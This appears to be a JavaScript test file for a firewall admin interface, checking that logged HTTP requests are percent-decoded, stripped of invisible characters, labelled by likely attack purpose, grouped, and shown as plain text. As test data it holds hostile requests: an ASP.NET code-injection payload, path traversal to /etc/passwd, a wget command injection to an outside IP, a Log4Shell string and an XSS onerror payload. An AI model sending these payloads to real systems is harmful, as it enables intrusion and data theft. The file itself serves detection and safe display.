/**
 * Requests made readable: what an attacker writes must be understood at a glance
 * and must not be able to pass for something else.
 */
import './dom-stub.js';
import test from 'node:test';
import assert from 'node:assert/strict';
import { byPurpose, purpose, readable, shortened } from '../../src/admin_ui/firewall/request.js';
import { requestCell, eventDetail } from '../../src/admin_ui/firewall/pieces.js';

/** From a real attack, cut by the server in the middle of a %XX. */
const ASPNET = 'GET /(X(A))/IVcs:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub'
    + '%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Write(%E2%80%9CNEMES%E2%8…';

function all(el) {
    return [el, ...el.children.flatMap(all)];
}

const words = (el) => all(el).map((e) => e.textContent).filter(Boolean).join(' ');

test('percent signs become the characters they stand for', () => {
    assert.deepEqual(readable(ASPNET), {
        method: 'GET',
        path: '/(X(A))/IVcs:”,1) ⏎ #If P=0 ⏎ End Sub ⏎ Shared Sub New ⏎ Dim r=HttpContext.Current.Response ⏎ r.Write(“NEMES…',
        changed: true,
    });
    for (const [request, path] of [
        ['GET /', '/'],
        ['GET /caff%C3%A8', '/caffè'],
        ['GET /%e4%bd%a0', '/你'],
        ['GET /%252e%252e%252fetc', '/../etc'],
        ['GET /100%', '/100%'],
        ['GET /a%zzb', '/a%zzb'],
        ['GET /%ff', '/\ufffd'],
        ['GET /a%', '/a%'],
        ['GET /x%2…', '/x…'],
        ['OPTIONS *', '*'],
    ]) {
        assert.equal(readable(request).path, path, request);
        assert.equal(readable(request).changed, request.split(' ')[1] !== path, request);
    }
});

test('what is not a request stays as it is', () => {
    assert.deepEqual(readable('ssh'), { method: '', path: 'ssh', changed: false });
    assert.deepEqual(readable('not HTTP'), { method: '', path: 'not HTTP', changed: false });
    assert.deepEqual(readable(undefined), { method: '', path: '', changed: false });
    assert.equal(purpose('ssh'), null);
    assert.equal(purpose(''), null);
});

test('nothing invisible gets through, nor what turns a text around', () => {
    const { path } = readable('GET /a%E2%80%AEgnp.exe%00%0D%0Ab%1B%5B31m%E2%80%8B%EF%BB%BFc%C2%85');
    assert.equal(path, '/a·gnp.exe· ⏎ b·[31m··c·');
    assert.doesNotMatch(path, /[\u0000-\u001f\u007f-\u009f\u200b-\u200f\u2028-\u202e\ufeff]/);
});

test('a guess at what they are after', () => {
    for (const [request, label] of [
        [ASPNET, 'ASP.NET code injection'],
        ['GET /.env', 'passwords and keys'],
        ['GET /app/.git/config', 'passwords and keys'],
        ['GET /wp-login.php', 'WordPress'],
        ['GET /%2e%2e/%2e%2e/etc/passwd', 'files of the system'],
        ['GET /cgi-bin/status.cgi', 'routers and cameras'],
        ['GET /x;wget%20http://203.0.113.9/a', 'command injection'],
        ['GET /$%7Bjndi:ldap://x%7D', 'Log4Shell'],
        ['GET /@vite/client', 'Vite development server'],
        ['GET /vendor/phpunit/x.php', 'PHP code injection'],
        ['POST /containers/create', 'Docker, Kubernetes or a database'],
        ['GET /actuator/health', 'Java server'],
        ['GET /robots.txt', 'crawler'],
        ['GET /favicon.ico', 'browser'],
        ['PROPFIND /', 'PROPFIND request'],
    ]) {
        assert.equal(purpose(request)?.label, label, request);
        assert.match(purpose(request).about, /\.$/);
    }
});

test('honest requests are not accused', () => {
    for (const path of [
        '/', '/index.html', '/api/heartbeat', '/api/v1/users/42', '/assets/app-3f2a.js', '/photos/2026/sea.jpg',
        '/files/report.zip', '/environment', '/login', '/admin', '/script/app.js', '/config.json',
    ]) {
        assert.equal(purpose(`GET ${path}`), null, path);
    }
});

test('requests with the same purpose are counted together', () => {
    const forms = Array.from({ length: 60 }, (_, n) => ({ what: ASPNET.replace('IVcs', `n${n}`), count: 1 }));
    const groups = byPurpose([{ what: 'GET /', count: 9 }, ...forms, { what: 'GET /.env', count: 2 }]);
    assert.deepEqual(groups.map(({ label, count, different }) => [label, count, different]), [
        ['ASP.NET code injection', 60, 60], ['GET /', 9, 1], ['passwords and keys', 2, 1],
    ]);
    assert.deepEqual(byPurpose([]), []);
});

test('a table has the short form, the detail all of it, as text', () => {
    assert.equal(shortened('abcdef', 6), 'abcdef');
    assert.equal(shortened('abcdefg', 6), 'abcde…');
    assert.equal(shortened('😀😀😀', 2), '😀…', 'no half characters');

    const hostile = 'GET /%3Cimg%20src=x%20onerror=alert(1)%3E';
    const cell = requestCell(hostile);
    assert.match(words(cell), /script injection GET \/<img src=x onerror=alert\(1\)>/);
    eventDetail({ outcome: 'would-block', kind: 'admin', name: '', request: hostile, rule: 'r', count: 1, first: 1, last: 1 });
    const modal = document.body.children.at(-1);
    assert.ok(words(modal).includes('As Received GET /%3Cimg%20src=x%20onerror=alert(1)%3E'));
    assert.match(words(modal), /It got in\. The rules would refuse it/);
    for (const el of [...all(cell), ...all(modal)]) assert.equal(el._html, '');
    document.dispatch('keydown', { key: 'Escape' });
});
